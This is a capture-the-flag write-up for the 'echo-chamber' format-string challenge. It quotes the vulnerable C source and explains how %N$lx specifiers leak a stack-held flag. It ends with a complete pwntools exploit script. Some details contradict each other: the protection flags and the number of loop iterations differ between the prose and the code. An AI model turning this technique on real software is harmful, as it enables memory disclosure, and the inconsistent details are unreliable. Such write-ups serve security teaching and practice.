---
title: echo-chamber
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Format-string bug in printf(input). The flag is read into a stack buffer before the vulnerable call, so it appears verbatim in the printf varargs and can be dumped with positional specifiers.
summary: N0v4CTF 2026 · format string leaks the flag straight off the stack
solver: w6rst
points: 500
files:
  - echo-chamber
  - chall.c
checksec:
  relro: Partial
  canary: false
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The handout includes the source (`chall.c`), which is short enough to quote:

```c
int main(void) {
    char flag[128], input[128];
    setbuf(stdout, NULL);
    fgets(flag, sizeof(flag), fopen("/flag.txt", "r"));

    for (int i = 0; i < 16; i++) {
        printf("> ");
        if (!fgets(input, sizeof(input), stdin)) break;
        printf(input);
    }
}
```

Two things matter:

1. `printf(input)` passes attacker data as the **format string**, with no variadic arguments.
2. `flag` is on the stack, already filled, for the whole lifetime of the process.

The loop gives 16 attempts on a single connection, and `fgets(input, 128, ...)` limits each line to 127 bytes (127 usable characters plus the newline).

Binary protections (`PIE`, `NX`, `Full RELRO`, canary) are irrelevant here: the flag is simply readable through the format string.

## Vulnerability

`printf(input)` with no arguments makes every `%p` read from the register-save area and then from the caller's stack. Since `flag[128]` lives in that same frame, its bytes are consumed as if they were integer arguments.

Measured layout with a local marker:

```text
arg 22 -> "NVR{LOCA"     (bytes 0..7)
arg 23 -> "L_MARKER"
arg 24 -> "..."          (8 bytes at a time)
...
```

The interesting subtlety is that args 1-3 sometimes contain the *tail* of the string (leftovers from the `fgets`/`strcspn` internals), so a naive `%p` scan can suggest the flag starts at arg 1. Checking the byte content is what shows the real start is arg 22.

Because the line cap is 127 bytes, a single format string can hold roughly 15 `%N$lx` specifiers.

## Exploitation

Batch the dump over the 16 loop iterations: eight lines of 15 specifiers already covers args 22..141, far more than the 128-byte buffer.

For each line, parse the hex values, pack each as 8 little-endian bytes, append, and stop at the first `}`. Printing the reconstructed bytes yields the flag directly; no libc or PIE knowledge is needed.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './x/echo-chamber/echo-chamber'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'   # 'debug' for packet tracing

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================


flag = b""
io = start()
io.recvuntil(b'> ')

for lo in range(22, 82, 15):
    sl(b",".join(("%%%d$lx" % i).encode() for i in range(lo, lo + 15)))
    line = io.recvuntil(b'> ', timeout=3).rsplit(b'> ', 1)[0]
    for chunk in line.split(b","):
        try:
            flag += int(chunk.strip(), 16).to_bytes(8, "little")
        except ValueError:
            pass
    if b"}" in flag:
        break

log.success("flag = " + flag[: flag.index(b"}") + 1].decode(errors="replace"))

io.interactive()
```
